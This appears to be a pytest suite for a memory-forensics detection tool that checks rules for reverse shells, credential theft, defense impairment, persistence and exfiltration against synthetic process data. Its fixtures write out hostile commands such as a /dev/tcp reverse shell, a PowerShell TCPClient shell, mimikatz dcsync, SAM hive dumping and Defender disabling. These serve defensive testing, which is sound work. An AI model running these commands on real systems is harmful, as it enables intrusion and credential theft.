"""
Coverage expansion (2.5): behaviour-pattern packs, parent/child packs, new plugin engines,
image-format checks and the YARA memory scan.  Each engine gets a positive case and a
benign look-alike that must stay quiet.  Fixture columns are checked against the
installed Volatility source, like tests/test_volatility_contract.py.
"""

import gzip
import io
import re
import tarfile
import zipfile

import pytest
import yaml

from deepprobe import attack_ids
from deepprobe.attack_mapping import RATIONALE, map_finding
from deepprobe.cli import compile_yara_for_vol, make_finding
from deepprobe.engines import REGISTRY, load_all
from deepprobe.imageformat import is_archive, is_candidate, sniff, unpack
from deepprobe.verdict import NEXT_STEPS, tier_of
from scenarios import LINUX_COMPROMISED, T0, row
from test_engines import ctx_for

from conftest import ROOT

load_all()
DET = yaml.safe_load((ROOT / "detections.yaml").read_text())


def rule(rid, os_key="windows"):
    return next(r for r in DET["os_profiles"][os_key]["detections"] if r["id"] == rid)


def run(rid, scenario, os_key="windows"):
    r = rule(rid, os_key)
    return REGISTRY[r["engine"]].fn(ctx_for(scenario, os_key), r.get("params") or {})


def W(procs):
    """Windows scenario from (pid, ppid, name, cmdline) tuples."""
    return {
        "windows.pslist": [row(**{"PID": pid, "PPID": ppid, "ImageFileName": name, "Offset(V)": pid, "Threads": 1,
                                  "Handles": 1, "SessionId": 1, "Wow64": False, "CreateTime": T0, "ExitTime": None,
                                  "File output": "Disabled"}) for pid, ppid, name, _ in procs],
        "windows.cmdline": [row(PID=pid, Process=name, Args=cmd) for pid, _, name, cmd in procs],
        "windows.dlllist": [],
    }


def L(procs, **extra):
    """Linux scenario from (pid, ppid, comm, args) tuples."""
    sc = {
        "linux.pslist": [row(**{"OFFSET (V)": pid, "PID": pid, "TID": pid, "PPID": ppid, "COMM": comm, "UID": 0,
                                "GID": 0, "EUID": 0, "EGID": 0, "CREATION TIME": T0, "File output": "Disabled"})
                         for pid, ppid, comm, _ in procs],
        "linux.psaux": [row(PID=pid, PPID=ppid, COMM=comm, ARGS=args) for pid, ppid, comm, args in procs],
    }
    sc.update(extra)
    return sc


BENIGN_WIN = [
    (4, 0, "System", ""), (700, 600, "svchost.exe", r"C:\Windows\system32\svchost.exe -k netsvcs -p"),
    (1500, 1400, "explorer.exe", r"C:\Windows\Explorer.EXE"),
    (4000, 1500, "chrome.exe", r'"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer'),
    (4100, 1500, "notepad.exe", r"notepad.exe C:\Users\bob\notes.txt"),
    (4200, 1500, "git.exe", "git push origin main"),
    (4300, 1500, "ssh.exe", "ssh admin@10.0.0.5"),
    (4400, 1500, "powershell.exe", "powershell.exe -NoProfile Get-Process"),
    (4500, 1500, "Code.exe", r"C:\Users\bob\AppData\Local\Programs\Microsoft VS Code\Code.exe"),
]

PACK_CASES = [
    ("remote_access_tools", (5000, 1500, "AnyDesk.exe", r"C:\ProgramData\AnyDesk.exe --service"), "T1219.002"),
    ("tunneling_tools", (5000, 1500, "ngrok.exe", "ngrok.exe tcp 3389"), "T1572"),
    ("tunneling_tools", (5000, 1500, "netsh.exe",
                         "netsh interface portproxy add v4tov4 listenport=8443 connectaddress=10.0.0.9"), "T1090"),
    ("tunneling_tools", (5000, 1500, "taskhsvc.exe", r"TaskData\Tor\taskhsvc.exe"), "T1090.003"),  # WannaCry
    ("defense_impairment", (5000, 1500, "icacls.exe", "icacls . /grant Everyone:F /T /C /Q"), "T1222.001"),
    ("cryptominer_activity", (5000, 1500, "svch0st.exe",
                              "svch0st.exe -o stratum+tcp://pool.example:3333 -u x --donate-level 1"), "T1496.001"),
    ("domain_discovery", (5000, 1500, "nltest.exe", "nltest /domain_trusts /all_trusts"), "T1482"),
    ("domain_discovery", (5000, 1500, "AdFind.exe", "AdFind.exe -f objectcategory=computer"), "T1087.002"),
    ("credential_theft_tools", (5000, 1500, "Rubeus.exe", "Rubeus.exe kerberoast /outfile:h.txt"), "T1558.003"),
    ("credential_theft_tools", (5000, 1500, "reg.exe", r"reg save HKLM\SAM C:\temp\sam.save"), "T1003.002"),
    ("credential_theft_tools", (5000, 1500, "m.exe", '"lsadump::dcsync /domain:corp.local /user:krbtgt"'),
     "T1003.006"),
    ("defense_impairment", (5000, 1500, "powershell.exe",
                            "powershell Set-MpPreference -DisableRealtimeMonitoring $true"), "T1685"),
    ("defense_impairment", (5000, 1500, "netsh.exe", "netsh advfirewall set allprofiles state off"), "T1686"),
    ("defense_impairment", (5000, 1500, "bcdedit.exe", "bcdedit /set {default} safeboot network"), "T1688"),
    ("service_stop_impact", (5000, 1500, "net.exe", "net stop MSSQLSERVER /y"), "T1489"),
    ("service_stop_impact", (5000, 1500, "taskkill.exe", "taskkill /f /im sqlservr.exe"), "T1489"),
    ("exfiltration_tools", (5000, 1500, "rclone.exe", "rclone.exe copy D:\\share mega:loot"), "T1567.002"),
    ("persistence_commands", (5000, 1500, "reg.exe",
                              r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v upd /d C:\u.exe"),
     "T1547.001"),
    ("persistence_commands", (5000, 1500, "reg.exe",
                              r'reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution '
                              r'Options\sethc.exe" /v Debugger /d cmd.exe'), "T1546.012"),
    ("persistence_commands", (5000, 1500, "schtasks.exe", "schtasks /create /tn upd /tr C:\\u.exe /sc onlogon"),
     "T1053.005"),
    ("reverse_shell_command", (5000, 1500, "powershell.exe",
                               "powershell $c=New-Object System.Net.Sockets.TCPClient('203.0.113.5',443);"
                               "$s=$c.GetStream();iex"), "T1059.001"),
]


@pytest.mark.parametrize("rid,proc,tech", PACK_CASES, ids=[f"{c[0]}-{c[2]}" for c in PACK_CASES])
def test_pack_fires_with_the_matched_technique(rid, proc, tech):
    ev = run(rid, W(BENIGN_WIN + [proc]))
    assert [e["pid"] for e in ev] == ["5000"], ev
    assert ev[0]["technique"] == tech
    f = make_finding(rule(rid), ev)
    assert f["mitre"] == [tech]                          # mapping narrowed to what was observed
    m = map_finding({**f, "evidence": [{**ev[0], "evidence_id": "x#1"}], "tier": "suspicious"})[0]
    assert m["technique"] == tech and m["basis"] == "observed" and m["evidence_ids"] == ["x#1"]


@pytest.mark.parametrize("rid", sorted({c[0] for c in PACK_CASES}))
def test_pack_quiet_on_ordinary_processes(rid):
    assert run(rid, W(BENIGN_WIN)) == []


def test_baseline_can_allow_an_approved_remote_tool():
    sc = W(BENIGN_WIN + [(5000, 1500, "TeamViewer.exe", r"C:\Program Files\TeamViewer\TeamViewer.exe")])
    r = rule("remote_access_tools")
    base = {"allowed_tools": {"remote_access": ["teamviewer.exe"]}}
    assert REGISTRY[r["engine"]].fn(ctx_for(sc, "windows", base), r["params"]) == []


def test_webshell_and_uac_bypass_parent_child():
    sc = W(BENIGN_WIN + [(6000, 600, "w3wp.exe", "w3wp.exe -ap DefaultAppPool"), (6100, 6000, "cmd.exe", "cmd /c whoami"),
                         (6200, 6000, "csc.exe", "csc.exe /noconfig"),
                         (6300, 1500, "fodhelper.exe", "fodhelper.exe"), (6400, 6300, "powershell.exe", "powershell"),
                         (6500, 1500, "cmd.exe", "cmd.exe")])
    web = run("webshell_activity", sc)
    assert [(e["pid"], e["parent"], e["technique"]) for e in web] == [("6100", "w3wp.exe", "T1505.003")]
    uac = run("uac_bypass", sc)
    assert [(e["pid"], e["technique"]) for e in uac] == [("6400", "T1548.002")]


def test_linux_reverse_shell_miner_and_service_shell():
    sc = L([(1, 0, "systemd", "/sbin/init"), (700, 1, "sshd", "/usr/sbin/sshd -D"), (710, 700, "bash", "-bash"),
            (800, 1, "nginx", "nginx: master process"), (810, 800, "sh", "sh -c id"),
            (900, 1, "bash", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"),
            (950, 1, "kworker", "./xmrig --url pool.example:3333 --donate-level 1")])
    assert [e["pid"] for e in run("reverse_shell_command", sc, "linux")] == ["900"]
    assert [e["pid"] for e in run("cryptominer_activity", sc, "linux")] == ["950"]
    shells = run("service_spawned_shell", sc, "linux")
    assert [(e["pid"], e["parent"]) for e in shells] == [("810", "nginx")]   # sshd -> bash is normal


# -- Windows plugin engines ---------------------------------------------------------

def test_process_ghosting_and_skeleton_key():
    sc = {"windows.malware.processghosting": [row(PID=7000, Process="evil.exe", Base=0x400000, FILE_OBJECT=0xFF01,
                                                  DeletePending=True, DeleteOnClose=False, Path=r"\Temp\x.exe")],
          "windows.malware.skeleton_key_check": [
              row(PID=612, Process="lsass.exe", **{"Skeleton Key Found": True, "rc4HmacInitialize": 0x7FF1,
                                                   "rc4HmacDecrypt": 0x7FF2}),
              row(PID=613, Process="lsass.exe", **{"Skeleton Key Found": False, "rc4HmacInitialize": 0x1,
                                                   "rc4HmacDecrypt": 0x2})]}
    g = run("process_ghosting", sc)
    assert g[0]["pid"] == "7000" and "DeletePending" in g[0]["Notes"]
    k = run("skeleton_key_patch", sc)
    assert [e["pid"] for e in k] == ["612"]
    assert tier_of({"id": "skeleton_key_patch", "weight": 15}) == "confirmed"


def test_vulnerable_driver_and_direct_syscalls():
    mod = lambda n: row(Offset=1, Base=0xF000, Size=0x1000, Name=n, Path=r"\SystemRoot\System32\drivers\\" + n,
                        **{"File output": "Disabled"})
    sc = {"windows.modules": [mod("ntfs.sys"), mod("RTCore64.sys"), mod("tcpip.sys")], "windows.modscan": [],
          "windows.malware.direct_system_calls": [row(Process="loader.exe", PID=7100, Range="0x1000-0x2000",
                                                      Address=0x1234, Disasm="mov r10, rcx; mov eax, 0x18; syscall")]}
    assert [e["Driver"] for e in run("vulnerable_driver_loaded", sc)] == ["RTCore64.sys"]
    assert [e["pid"] for e in run("direct_syscalls", sc)] == ["7100"]


def test_shell_with_network_windows_and_linux():
    net = lambda pid, owner, faddr, state: row(Offset=pid, Proto="TCPv4", LocalAddr="10.0.0.5", LocalPort=50000,
                                               ForeignAddr=faddr, ForeignPort=443, State=state, PID=pid, Owner=owner,
                                               Created=T0)
    sc = {"windows.netscan": [net(1, "powershell.exe", "203.0.113.5", "ESTABLISHED"),
                              net(2, "chrome.exe", "142.250.1.1", "ESTABLISHED"),
                              net(3, "cmd.exe", "127.0.0.1", "ESTABLISHED")]}
    assert [e["pid"] for e in run("shell_with_network", sc)] == ["1"]
    lin = run("shell_with_network", {**LINUX_COMPROMISED, "linux.sockstat": [
        row(NetNS=1, **{"Process Name": "bash"}, PID=900, TID=900, FD=3, **{"Sock Offset": 0x1}, Family="AF_INET",
            Type="STREAM", Proto="TCP", **{"Source Addr": "10.0.0.30", "Source Port": 40001,
                                           "Destination Addr": "203.0.113.9", "Destination Port": 4444},
            State="ESTABLISHED", Filter=None)]}, "linux")
    assert [e["pid"] for e in lin] == ["900"]


# -- Linux / macOS plugin engines ------------------------------------------------------

def test_unix_malfind_skips_jit_and_flags_elf():
    mf = lambda pid, proc, hexd: row(PID=pid, Process=proc, Start=0x7F0000, End=0x7F1000, Path=None,
                                     Protection="rwx", Hexdump=hexd, Disasm="", **{"File output": "Disabled"})
    sc = {**LINUX_COMPROMISED, "linux.malware.malfind": [
        mf(1337, "kdevtmpfsi", "7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00  .ELF............"),
        mf(2000, "java", "48 89 e5 00 00 00 00 00 00 00 00 00 00 00 00 00  H..............")]}
    ev = run("unix_code_injection", sc, "linux")
    assert [e["pid"] for e in ev] == ["1337"] and "ELF header" in ev[0]["Notes"]


def test_linux_kernel_hooks_keyboard_and_creds():
    sc = {**LINUX_COMPROMISED,
          "linux.malware.check_afinfo": [row(**{"Symbol Name": "tcp4_seq_afinfo", "Member": "seq_show",
                                                "Handler Address": 0xDEAD})],
          "linux.malware.check_idt": [row(Index=0, Address=0xFFFF1, Module="__kernel__", Symbol="divide_error"),
                                      row(Index=0x80, Address=0xBAD, Module=None, Symbol=None)],
          "linux.malware.tty_check": [row(Name="tty1", Address=0xFFFF2, Module="__kernel__", Symbol="n_tty_receive_buf")],
          "linux.malware.keyboard_notifiers": [row(Address=0xBEEF, Module=None, Symbol=None),
                                               row(Address=0xFFFF3, Module="__kernel__", Symbol="kbd_notify")],
          "linux.malware.check_creds": [row(CredVAddr=0xC1, PIDs="1, 1337"),   # user process with init's creds
                                        row(CredVAddr=0xC2, PIDs="2, 90")]}    # kernel threads: normal
    hooks = run("linux_kernel_hooks", sc, "linux")
    assert sorted(h["Table"] for h in hooks) == ["IDT", "afinfo"]
    kb = run("linux_keyboard_notifier", sc, "linux")
    assert [k["Handler"] for k in kb] == ["0xbeef"]
    cr = run("linux_shared_creds", sc, "linux")
    assert [c["pid"] for c in cr] == ["1337"]


def test_linux_fileless_exec():
    sc = L([(1, 0, "systemd", "/sbin/init"), (3000, 1, "x", "/proc/self/fd/3")],
           **{"linux.lsof": [row(PID=3100, TID=3100, Process="y", FD=4, Path="/memfd:payload (deleted)",
                                 Device="0:1", Inode=1, Type="REG", Mode="rwx", Changed=None, Modified=None,
                                 Accessed=None, Size=1),
                             row(PID=3200, TID=3200, Process="vim", FD=4, Path="/home/a/.notes.swp",
                                 Device="8:1", Inode=2, Type="REG", Mode="rw", Changed=None, Modified=None,
                                 Accessed=None, Size=1)]})
    assert sorted(e["pid"] for e in run("linux_fileless_exec", sc, "linux")) == ["3000", "3100"]


def test_mac_kernel_hooks():
    h = lambda mod: row(**{"Table Address": 1, "Table Name": "SysCall", "Index": 5, "Handler Address": 0xF,
                           "Handler Module": mod, "Handler Symbol": "x"})
    sc = {"mac.check_syscall": [h("kernel"), h("UNKNOWN")], "mac.check_trap_table": [], "mac.check_sysctl": []}
    assert len(run("mac_kernel_hooks", sc, "macos")) == 1


def test_yara_memory_scan_groups_matches_per_process_and_rule(tmp_path):
    (tmp_path / "t.yar").write_text('rule CobaltStrike_Test { strings: $a = "beacon" condition: $a }')
    compiled, status = compile_yara_for_vol(tmp_path, tmp_path / "out")
    assert compiled and "compiled" in status
    from deepprobe.vol import job_key
    params = {"_yara_compiled": compiled}
    key = job_key("windows.vadyarascan", ("--yara-compiled-file", compiled))
    yrow = lambda off: row(Offset=off, PID=3000, CreateTime=T0, PPID=1, ImageFileName="svchost.exe", SessionId=1,
                           Threads=1, Rule="CobaltStrike_Test", Component="$a", Value="beacon")
    sc = {**W(BENIGN_WIN), f"windows.vadyarascan__{key}": [yrow(1), yrow(2)]}
    from deepprobe.vol import PluginResult, flatten
    ctx = ctx_for(W(BENIGN_WIN), "windows")
    ctx._results[key] = PluginResult(key=key, plugin="windows.vadyarascan", status="ok",
                                     rows=flatten(sc[f"windows.vadyarascan__{key}"]))
    ev = REGISTRY["yara_memory_scan"].fn(ctx, params)
    assert ev == [{"pid": "3000", "name": "svchost.exe", "Rule": "CobaltStrike_Test", "Offset": "0x1",
                   "Matches": 2, "Sample": "beacon"}]
    assert REGISTRY["yara_memory_scan"].fn(ctx, {}) == []        # not requested -> nothing


def test_yara_compile_reports_missing_and_broken_rules(tmp_path):
    assert compile_yara_for_vol(tmp_path / "none", tmp_path)[0] == ""
    (tmp_path / "bad.yar").write_text("rule broken { condition: }")
    path, status = compile_yara_for_vol(tmp_path, tmp_path / "o")
    assert path == "" and "failed to compile" in status


# -- every rule is documented -----------------------------------------------------------

@pytest.mark.parametrize("os_key", ["windows", "linux", "macos"])
def test_every_new_rule_has_rationale_next_step_and_valid_techniques(os_key):
    from deepprobe.engines.patterns import PACKS, PARENT_PACKS
    problems = []
    for r in DET["os_profiles"][os_key]["detections"]:
        if not r.get("enabled", True) or r["engine"] in ("correlated_findings", "network_enrichment"):
            continue
        for t in attack_ids.techniques_only(r.get("mitre", [])):
            if not attack_ids.name(t):
                problems.append(f"{r['id']}: unknown technique {t}")
            if os_key == "windows" or r["engine"] in REGISTRY and r["engine"] in (
                    "process_patterns", "parent_child_patterns") or r["id"] in RATIONALE:
                if t not in RATIONALE.get(r["id"], {}):
                    problems.append(f"{r['id']}: no rationale for {t}")
        p = (r.get("params") or {}).get("pack")
        if r["engine"] == "process_patterns" and p not in PACKS:
            problems.append(f"{r['id']}: unknown pack {p}")
        if r["engine"] == "parent_child_patterns" and p not in PARENT_PACKS:
            problems.append(f"{r['id']}: unknown parent pack {p}")
        if r["engine"] in ("process_patterns", "parent_child_patterns", "process_ghosting", "skeleton_key",
                           "vulnerable_driver", "direct_syscalls", "shell_with_network", "unix_malfind",
                           "linux_kernel_hooks", "linux_keyboard_notifier", "linux_shared_creds",
                           "linux_fileless_exec", "mac_kernel_hooks", "yara_memory_scan") \
                and r["id"] not in NEXT_STEPS:
            problems.append(f"{r['id']}: no next step")
    assert problems == []


def test_pattern_techniques_are_listed_on_their_rules():
    """A pattern's technique must be one its rule declares, or the mapping would be dropped/unexplained."""
    from deepprobe.engines.patterns import PACKS, technique_of
    problems = []
    for os_key, prof in DET["os_profiles"].items():
        for r in prof["detections"]:
            if r["engine"] != "process_patterns":
                continue
            pack = r["params"]["pack"]
            for label, _ in PACKS[pack]:
                t = technique_of(pack, label)
                if os_key == "windows" and t not in r["mitre"] and not label.lower().startswith(("linux", "macos",
                                                                                                "shadow", "keychain")):
                    problems.append(f"{os_key}/{r['id']}: {label} -> {t}")
    assert problems == []


# -- fixture columns are Volatility's real columns -------------------------------------------

def test_new_fixture_columns_match_volatility():
    pytest.importorskip("volatility3")
    from test_volatility_contract import _columns
    samples = {
        "windows.malware.processghosting": ["PID", "Process", "Base", "FILE_OBJECT", "DeletePending",
                                            "DeleteOnClose", "Path"],
        "windows.malware.skeleton_key_check": ["PID", "Process", "Skeleton Key Found", "rc4HmacInitialize",
                                               "rc4HmacDecrypt"],
        "windows.malware.direct_system_calls": ["Process", "PID", "Range", "Address", "Disasm"],
        "windows.vadyarascan": ["Offset", "PID", "CreateTime", "PPID", "ImageFileName", "SessionId", "Threads",
                                "Rule", "Component", "Value"],
        "linux.malware.check_afinfo": ["Symbol Name", "Member", "Handler Address"],
        "linux.malware.check_idt": ["Index", "Address", "Module", "Symbol"],
        "linux.malware.tty_check": ["Name", "Address", "Module", "Symbol"],
        "linux.malware.keyboard_notifiers": ["Address", "Module", "Symbol"],
        "linux.malware.malfind": ["PID", "Process", "Start", "End", "Path", "Protection", "Hexdump", "Disasm",
                                  "File output"],
        "mac.check_syscall": ["Table Address", "Table Name", "Index", "Handler Address", "Handler Module",
                              "Handler Symbol"],
    }
    bad = []
    for plugin, cols in samples.items():
        real = _columns(plugin)
        if real is None:
            continue
        bad += [f"{plugin}: {c}" for c in cols if not any(re.fullmatch(p, c) for p in real)]
    assert bad == []


# -- image formats ---------------------------------------------------------------------------

@pytest.mark.parametrize("head,kind,supported", [
    (b"EMiL" + b"\x01\x00\x00\x00", "lime", True),
    (b"AVML" + b"\x02\x00\x00\x00", "avml", True),
    (b"PAGEDU64", "crashdump", True),
    (b"MDMP\x93\xa7", "minidump", False),
    (b"HIBR" + b"\x00" * 8, "hibernation", False),
    (b"wake" + b"\x00" * 8, "hibernation", False),
    (b"\x7fELF" + b"\x02\x01\x01" + b"\x00" * 9 + b"\x04\x00", "elfcore", True),
    (b"\x7fELF" + b"\x02\x01\x01" + b"\x00" * 9 + b"\x02\x00", "elf-program", False),
    (b"QEVM\x00\x00\x00\x03", "qemu", True),
    (b"EVF\x09\x0d\x0a\xff\x00", "ewf", False),
    (b"\xd0\xbe\xd2\xbe", "vmware-meta", False),
    (b"\x1f\x8b\x08", "gzip", False),
    (b"\x00" * 64, "raw", True),
])
def test_sniff(tmp_path, head, kind, supported):
    f = tmp_path / "img.bin"
    f.write_bytes(head + b"\x00" * 4096)
    fmt = sniff(f)
    assert (fmt.kind, fmt.supported) == (kind, supported)
    if not supported:
        assert fmt.advice


def test_picker_hides_archives_and_vm_metadata(tmp_path):
    for n in ("a.vmem", "a.vmss", "b.raw", "c.zip", "d.tar.gz", "notes.txt", ".hidden"):
        (tmp_path / n).write_bytes(b"x")
    assert sorted(p.name for p in tmp_path.iterdir() if is_candidate(p)) == ["a.vmem", "b.raw"]
    assert sorted(p.name for p in tmp_path.iterdir() if is_archive(p)) == ["c.zip", "d.tar.gz"]


def test_unpack_zip_gz_tar_and_block_path_traversal(tmp_path):
    z = tmp_path / "img.zip"
    with zipfile.ZipFile(z, "w") as zf:
        zf.writestr("mem/host.raw", b"RAW")
        zf.writestr("../../escape.txt", b"no")
    assert [p.name for p in unpack(z)] == ["host.raw"]
    assert not (tmp_path.parent / "escape.txt").exists()
    g = tmp_path / "x.lime.gz"
    g.write_bytes(gzip.compress(b"EMiL"))
    assert [p.read_bytes() for p in unpack(g)] == [b"EMiL"]
    t = tmp_path / "w.elf.tar.gz"
    with tarfile.open(t, "w:gz") as tf:
        data = b"\x7fELF"
        info = tarfile.TarInfo("wannacry.elf")
        info.size = len(data)
        tf.addfile(info, io.BytesIO(data))
        evil = tarfile.TarInfo("/etc/passwd_x")
        evil.size = 1
        tf.addfile(evil, io.BytesIO(b"x"))
    assert [p.name for p in unpack(t)] == ["wannacry.elf"]


# -- gap closing (techniques per evidence, lateral tools, Linux persistence/secrets) --------------

def test_lateral_movement_tools():
    sc = W(BENIGN_WIN + [(5000, 600, "PSEXESVC.exe", r"C:\Windows\PSEXESVC.exe"),
                         (5100, 1500, "powershell.exe", "Invoke-Command -ComputerName fs01 -ScriptBlock {hostname}")])
    ev = run("lateral_movement_tools", sc)
    assert sorted((e["pid"], e["technique"]) for e in ev) == [("5000", "T1569.002"), ("5100", "T1021.006")]
    assert make_finding(rule("lateral_movement_tools"), ev)["mitre"] == ["T1569.002", "T1021.006"]


def test_lolbin_and_etw_map_each_record_to_its_own_technique():
    sc = W(BENIGN_WIN + [(5000, 1500, "certutil.exe", "certutil -urlcache -split -f http://x/a.exe a.exe"),
                         (5100, 1500, "mshta.exe", "mshta http://x/a.hta"),
                         (5200, 1500, "wevtutil.exe", "wevtutil cl Security")])
    lol = run("lolbin_enhanced", sc)
    assert sorted(e["technique"] for e in lol) == ["T1105", "T1218.005"]
    f = make_finding(rule("lolbin_enhanced"), lol)
    assert sorted(f["mitre"]) == ["T1105", "T1218.005"]
    etw = run("etw_patching", {**sc, "windows.etwpatch": []})
    assert [e["technique"] for e in etw] == ["T1685.005"]


def test_linux_persistence_split_and_env_secrets():
    sc = L([(1, 0, "systemd", "/sbin/init"),
            (100, 1, "bash", "bash -c systemctl enable evil.service"),
            (101, 1, "sh", "sh -c echo /tmp/x.so > /etc/ld.so.preload")],
           **{"linux.envars": [row(PID=100, PPID=1, COMM="bash", KEY="AWS_SECRET_ACCESS_KEY", VALUE="abc"),
                               row(PID=100, PPID=1, COMM="bash", KEY="PATH", VALUE="/usr/bin")]})
    ev = run("persistence_commands", sc, "linux")
    assert sorted(e["technique"] for e in ev) == ["T1543.002", "T1574.006"]
    sec = run("envars_secrets", sc, "linux")
    assert [e["Variable"] for e in sec] == ["AWS_SECRET_ACCESS_KEY"]


def test_attrib_hide_is_defense_impairment():
    ev = run("defense_impairment", W(BENIGN_WIN + [(5000, 1500, "attrib.exe", "attrib +h +s C:\\ProgramData\\x")]))
    assert ev[0]["technique"] == "T1564.001"


# -- coverage catalogue ---------------------------------------------------------------------------

def test_coverage_catalogue_ids_are_current_attack_ids():
    cat = yaml.safe_load((ROOT / "attack" / "memory_coverage.yaml").read_text())
    unknown = [t["id"] for t in cat["techniques"] + cat["not_in_memory"] if not attack_ids.name(t["id"])]
    assert unknown == []
    assert all(t["memory"] in ("yes", "partial") and set(t["os"]) <= set("wlm") for t in cat["techniques"])


def test_coverage_document_is_up_to_date():
    import subprocess
    import sys
    r = subprocess.run([sys.executable, "tools/coverage_report.py", "--check"], cwd=ROOT)
    assert r.returncode == 0, "doc/coverage.md is stale: run python tools/coverage_report.py"


def test_yara_forge_refresh_only_stale_downloaded_packages(tmp_path, monkeypatch):
    import os
    import time
    from deepprobe import yara_rules
    calls = []
    monkeypatch.setattr(yara_rules, "fetch", lambda d, pkg: calls.append(pkg) or {"rules": 5000})
    assert yara_rules.refresh(tmp_path) == [] and calls == []            # nothing downloaded -> nothing fetched
    f = tmp_path / "yara-forge-core.yar"
    f.write_text("rule a { condition: true }")
    monkeypatch.delenv("DEEPPROBE_OFFLINE", raising=False)
    assert yara_rules.refresh(tmp_path) == []                              # fresh copy
    old = time.time() - 8 * 86400
    os.utime(f, (old, old))
    assert yara_rules.refresh(tmp_path) == ["core: 5000 rules"] and calls == ["core"]
    monkeypatch.setenv("DEEPPROBE_OFFLINE", "1")
    assert yara_rules.refresh(tmp_path) == []                              # offline: never fetch


def test_yara_forge_refresh_failure_keeps_old_rules(tmp_path, monkeypatch):
    import os
    import time
    from deepprobe import yara_rules
    monkeypatch.delenv("DEEPPROBE_OFFLINE", raising=False)
    f = tmp_path / "yara-forge-core.yar"
    f.write_text("rule a { condition: true }")
    os.utime(f, (time.time() - 30 * 86400,) * 2)

    def boom(d, pkg):
        raise ConnectionError("offline")
    monkeypatch.setattr(yara_rules, "fetch", boom)
    res = yara_rules.refresh(tmp_path)
    assert "keeping the copy" in res[0] and f.read_text().startswith("rule a")


def test_oids_and_versions_are_not_ip_addresses():
    from deepprobe.payload import network_indicators
    text = ("cert 2.5.29.19 2.5.4.3 1.2.840.113549 ver 6.1.1.9 2.1.0.2 oid 1.3.6.1.4.1.311.10.3.4 "
            "c2 41.168.5.140:8080 and 130.89.149.57")
    ips = sorted(v for t, v in network_indicators(text) if t.startswith("ip"))
    assert ips == ["130.89.149.57", "41.168.5.140:8080"]


def test_threatfox_needs_auth_key_and_is_skipped_cleanly(monkeypatch, capsys, tmp_path):
    from deepprobe import enrichment
    import requests
    calls = []

    class R:
        text = "# none\n"
        def raise_for_status(self): pass
        def json(self): return {"query_status": "ok", "data": [{"ioc": "198.51.100.9:443", "ioc_type": "ip:port"}]}
    monkeypatch.setattr(requests, "get", lambda *a, **k: R())
    monkeypatch.setattr(requests, "post", lambda url, **k: calls.append(k.get("headers")) or R())
    monkeypatch.delenv("ABUSECH_AUTH_KEY", raising=False)
    e = enrichment.Enricher(online=True)
    assert "threatfox" not in e.feeds and calls == []
    assert "threatfox skipped: it needs ABUSECH_AUTH_KEY" in capsys.readouterr().out
    assert e.status["threatfox"] == "skipped: needs ABUSECH_AUTH_KEY"
    e = enrichment.Enricher(online=True, abusech_key="k123")
    assert calls == [{"Auth-Key": "k123"}] and "198.51.100.9" in e.feeds["threatfox"]


def test_feeds_are_configurable_and_keyless_reputation_works(monkeypatch, tmp_path):
    """Without any key, Spamhaus DROP (CIDR), blocklist.de and Tor still give a reputation."""
    from deepprobe import enrichment
    import requests
    monkeypatch.delenv("ABUSECH_AUTH_KEY", raising=False)
    bodies = {
        "drop": '{"cidr":"203.0.113.0/24","sblid":"SBL1","rir":"ripencc"}\n{"type":"metadata","timestamp":1}\n',
        "bl": "198.51.100.7\n198.51.100.8\n",
        "tor": "192.0.2.50\n",
    }

    class R:
        def __init__(self, t): self.text = t
        def raise_for_status(self): pass
    monkeypatch.setattr(requests, "get", lambda url, **k: R(bodies[url.split("//")[1].split(".")[0]]))
    cfg = tmp_path / "feeds.yaml"
    cfg.write_text("""feeds:
  - {name: spamhaus_drop, url: "https://drop.example/x", weight: 10, label: "Spamhaus DROP"}
  - {name: blocklist_de, url: "https://bl.example/x", weight: 4, label: "blocklist.de attackers"}
  - {name: tor_exit, url: "https://tor.example/x", weight: 3, label: "Tor exit node"}
  - {name: off, url: "https://never.example/x", weight: 10, enabled: false}
  - {name: threatfox, type: threatfox_api, needs: ABUSECH_AUTH_KEY, weight: 8}
""")
    e = enrichment.Enricher(online=True, feeds_file=cfg, cache_path=tmp_path / "cache.json")
    assert "off" not in e.config and e.status["threatfox"].startswith("skipped")
    drop = e.lookup("203.0.113.77")                     # inside the DROP /24
    assert drop["reputation"] == "Malicious" and drop["osint_sources"] == "spamhaus_drop"
    assert e.lookup("198.51.100.7")["reputation"] == "Suspicious"
    tor = e.lookup("192.0.2.50")
    assert tor["reputation"] == "Unknown" and "Tor exit" in tor["osint_labels"]
    assert e.lookup("8.8.8.8")["osint_sources"] == "none"
    # the cache is reused, and invalidated when the feed list changes
    monkeypatch.setattr(requests, "get", lambda *a, **k: (_ for _ in ()).throw(AssertionError("refetch")))
    assert enrichment.Enricher(online=True, feeds_file=cfg, cache_path=tmp_path / "cache.json") \
        .lookup("203.0.113.5")["reputation"] == "Malicious"
    cfg.write_text(cfg.read_text().replace("enabled: false", "enabled: true"))
    try:
        enrichment.Enricher(online=True, feeds_file=cfg, cache_path=tmp_path / "cache.json")
        refetched = False
    except AssertionError:
        refetched = True
    assert refetched is False      # fetch errors are caught per feed, never raised
    assert enrichment.parse_feed("# c\n1.2.3.4,foo\n; x\n10.0.0.0/8 ; SBL\nnot an ip\n") == {"1.2.3.4", "10.0.0.0/8"}


def test_shipped_feeds_file_is_valid():
    from deepprobe.enrichment import load_feed_config
    feeds = load_feed_config(ROOT / "feeds.yaml")
    names = [f["name"] for f in feeds]
    assert "sslbl" not in names and {"spamhaus_drop", "blocklist_de", "threatfox"} <= set(names)
    assert "netapi_honeypot" not in names               # example feed, off by default
    assert all(f.get("url") or f.get("type") == "threatfox_api" for f in feeds)


class _Resp:
    def __init__(self, code=200, data=None, text=""):
        self.status_code, self._data, self.text = code, data or {}, text

    def json(self):
        return self._data

    def raise_for_status(self):
        if self.status_code >= 400:
            raise RuntimeError(f"HTTP {self.status_code}")


def _fake_services(otx, greynoise):
    """requests.get stand-in: OTX and GreyNoise answers by IP; everything else 404."""
    def get(url, **kw):
        if "otx.alienvault.com" in url:
            ip = url.split("/IPv4/")[1].split("/")[0]
            return _Resp(data=otx.get(ip, {"pulse_info": {"count": 0, "pulses": []}}))
        if "api.greynoise.io" in url:
            ip = url.rsplit("/", 1)[1]
            v = greynoise.get(ip)
            return v if isinstance(v, _Resp) else _Resp(404) if v is None else _Resp(data=v)
        return _Resp(404)
    return get


